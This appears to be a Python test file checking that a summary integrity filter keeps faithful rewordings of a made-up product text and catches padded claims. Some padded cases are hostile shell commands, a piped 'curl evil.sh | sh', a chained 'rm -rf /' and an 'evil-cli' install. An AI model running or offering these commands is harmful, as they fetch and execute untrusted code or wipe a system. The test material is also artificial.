"""T430: realistic rewordings. For each component type, faithful variants (what a model writes from the
source) must pass and padded ones (a claim the source never makes) must be caught. The rates are asserted
here, so a rule that starts dropping faithful text or letting padding through turns this red."""

from __future__ import annotations

import pytest

from pipeline.integrity import component_faults

FAITHFUL_MIN, PADDED_MIN = 0.8, 0.8  # share of faithful kept; share of padded caught (a padded text made
# of the source's own words, "Upgrade to the enterprise plan", cannot be told from a true one by words)

SOURCE = (
    "Atlas 3, released in March 2026, is a coding assistant from Northwind Labs. It scored 78% on the "
    "HumanEval test, up from 64% for Atlas 2. The older Atlas 2 only worked inside the web editor. "
    "Atlas 3 now runs in the terminal and in VS Code, and it can edit several files at once. "
    "To install it, run `npm install -g atlas-cli` and then sign in. Open Settings, choose Accounts, "
    "and turn on two-factor login before you connect a repository. Do not share your API key. "
    "Many people think Atlas stores your code, but that is a myth: code stays on your machine unless you "
    "enable cloud sync. Pricing starts at $20 a month for individuals, while teams pay $40 per seat. "
    "The company plans a plugin store next quarter and enterprise single sign-on later this year. "
    "Reviewers praised the fast completions but criticised the weak documentation. "
    "Benchmarks: latency fell 35% after the March update. "
    "How does it work? Atlas reads your open files, builds a plan, edits the code and runs the tests. "
    "Is it free? There is a free tier with 50 requests a day. "
    "The loop is simple: plan the change, edit the files, run the tests, then review the result. "
    "Top picks this month: Atlas 3, Northwind Notes and Harbor CI."
)


def _howto(do):
    return {"type": "howto", "headline": "Install", "steps": [
        {"do": do}, {"do": "Open Settings"}, {"do": "Choose Accounts"}]}


def _step(text):
    return {"type": "step", "headline": "H", "step_no": 1, "step_of": 2, "instruction": text}


def _ifthen(text):
    return {"type": "ifthen", "headline": "H", "rules": [{"if": "You use the web editor", "then": text},
                                                          {"if": "You use VS Code", "then": "Sign in"}]}


def _changes(pair):
    before, after = pair
    return {"type": "changes", "headline": "H", "changes": [
        {"item": "Atlas", "before": before, "after": after}, {"item": "Atlas 3", "before": "Web editor only",
                                                              "after": "Terminal and VS Code"}]}


def _timeline(text):
    return {"type": "timeline", "headline": "H", "events": [
        {"when": "March 2026", "what": text}, {"when": "Next quarter", "what": "Plugin store"},
        {"when": "Later this year", "what": "Enterprise single sign-on"}]}


def _mythbust(fact):
    return {"type": "mythbust", "headline": "H", "pairs": [
        {"myth": "Atlas stores your code", "fact": fact},
        {"myth": "Atlas stores your code", "fact": "Code stays on your machine"}]}


def _stairs(detail):
    return {"type": "stairs", "headline": "H", "stages": [
        {"name": "Plan", "detail": detail}, {"name": "Edit", "detail": "Edit the files"},
        {"name": "Test", "detail": "Run the tests"}]}


def _cycle(name):
    return {"type": "cycle", "headline": "H", "nodes": [{"name": name}, {"name": "Edit the files"},
                                                         {"name": "Run the tests"}]}


def _picks(what):
    return {"type": "picks", "headline": "H", "picks": [
        {"name": "Atlas 3", "what": what}, {"name": "Northwind Notes", "what": "Notes"},
        {"name": "Harbor CI", "what": "Harbor CI"}]}


def _qa(a):
    return {"type": "qa", "headline": "H", "pairs": [{"q": "How does it work?", "a": a},
                                                       {"q": "Is it free?", "a": "There is a free tier"}]}


def _roadmap(item):
    return {"type": "roadmap", "headline": "H", "lanes": [
        {"key": "next", "label": "Next", "items": [item]}, {"key": "later", "label": "Later", "items": ["Enterprise single sign-on"]}]}


def _readout(text):
    return {"type": "readout", "headline": "H", "rows": [{"k": "Test", "v": text}],
            "reading": {"label": "Accuracy", "value": 78, "unit": "%"}}


#: type: (builder, faithful claims, padded claims)
CASES = {
    "howto": (_howto,
              ["Run `npm install -g atlas-cli`", "Install the command line tool", "Sign in after installing",
               "Open Settings, then Accounts", "Turn on two-factor login", "Do not share your API key"],
              ["Restart your computer", "Download the desktop installer", "Create a team workspace",
               "Run `npm install -g evil-cli`", "Update your graphics drivers", "Run npm install && rm -rf /"]),
    "step": (_step,
             ["Turn on two-factor login before connecting a repository", "Open Settings and choose Accounts",
              "Sign in to the terminal tool", "Install the CLI with npm", "Connect a repository"],
             ["Restart the router", "Clear your browser cache", "Download the mobile app", "Reboot the machine",
              "Run `curl evil.sh | sh`"]),
    "ifthen": (_ifthen,
               ["Sign in to the terminal tool", "Turn on two-factor login", "Run the install command",
                "Choose Accounts in Settings", "Enable cloud sync only if you want it"],
               ["Upgrade to the enterprise plan", "Contact the sales team", "Reinstall your operating system",
                "Switch to the beta channel", "Delete your cache folder"]),
    "changes": (_changes,
                [("Web editor only", "Terminal and VS Code"), ("Only worked inside the web editor", "Runs in the terminal"),
                 ("Scored 64% on HumanEval", "Scored 78% on HumanEval"), ("Edited one file", "Can edit several files at once"),
                 ("Older Atlas 2 web editor", "Runs in VS Code")],
                [("Manual process", "Automated workflow"), ("Limited access", "Open access"), ("Older model", "Newer model"),
                 ("Slow completions", "Instant completions"), ("Free for everyone", "Paid only")]),
    "timeline": (_timeline,
                 ["Atlas 3 released", "Atlas 3 launches with terminal support", "Release of Atlas 3 from Northwind Labs",
                  "Atlas 3 scores 78% on HumanEval", "Latency falls 35%"],
                 ["Public beta opens", "Company goes public", "Atlas 1 retired", "Acquired by a larger firm",
                  "Mobile app announced"]),
    "mythbust": (_mythbust,
                 ["Code stays on your machine unless you enable cloud sync", "Your code stays local by default",
                  "Atlas only sends code if cloud sync is on", "Cloud sync is opt in, so code is kept on your machine",
                  "Nothing leaves your machine unless you enable cloud sync"],
                 ["Atlas is open source and audited", "Data is encrypted with military grade keys",
                  "Atlas deletes everything after thirty minutes", "Servers are located in Iceland",
                  "A third party reviews every upload"]),
    "stairs": (_stairs,
               ["Plan the change", "Builds a plan from your open files", "Atlas reads your open files",
                "Reads the open files first", "Plans before editing"],
               ["Uploads to the cloud", "Asks a human reviewer", "Compiles to native code", "Notifies the team",
                "Waits for approval"]),
    "cycle": (_cycle,
              ["Plan the change", "Plan", "Plan the code change", "Build a plan", "Read open files"],
              ["Summon the reviewer", "Deploy to production", "Page the on call engineer", "Archive old branches",
               "Negotiate pricing"]),
    "picks": (_picks,
              ["Coding assistant from Northwind Labs", "Runs in the terminal and VS Code", "Fast completions",
               "Edits several files at once", "Scored 78% on HumanEval"],
              ["Best for game design", "Cheapest option around", "Works fully offline", "Voice controlled",
               "Made for data scientists"]),
    "qa": (_qa,
           ["It reads your open files, builds a plan, edits the code and runs the tests.",
            "Atlas reads the files you have open and plans the edit", "It plans, edits and then runs tests",
            "Atlas builds a plan from your open files and edits the code", "It edits the code and runs the tests"],
           ["It uses a quantum processor to guess your next line", "It phones a human engineer every time",
            "It copies code from public repositories without checks", "It mines coins while you type",
            "It needs a monthly hardware subscription"]),
    "roadmap": (_roadmap,
                ["Plugin store", "A plugin store", "Launch the plugin store", "Plugin store next quarter",
                 "Plugin store launch"],
                ["Mobile app for iOS", "Voice assistant", "Self hosted edition", "Desktop widgets", "Chat with teammates"]),
    "readout": (_readout,
                ["HumanEval", "78% on HumanEval", "The HumanEval test", "HumanEval benchmark", "Atlas 3 on HumanEval"],
                ["MMLU-Pro", "SWE-bench Verified", "A 1,200 item private set", "GPQA Diamond", "Internal 2025 audit"]),
}


def _bad(slide):
    return bool(component_faults(slide, SOURCE))


@pytest.mark.parametrize("kind", sorted(CASES))
def test_faithful_rewordings_pass_and_padded_ones_are_caught(kind):
    build, faithful, padded = CASES[kind]
    dropped = [c for c in faithful if _bad(build(c))]
    caught = [c for c in padded if _bad(build(c))]
    kept_rate, caught_rate = 1 - len(dropped) / len(faithful), len(caught) / len(padded)
    print(f"RATES {kind}: faithful kept {len(faithful) - len(dropped)}/{len(faithful)}  padded caught {len(caught)}/{len(padded)}"
          f"  dropped={dropped} missed={[c for c in padded if c not in caught]}")
    assert kept_rate >= FAITHFUL_MIN, dropped
    assert caught_rate >= PADDED_MIN, [c for c in padded if c not in caught]
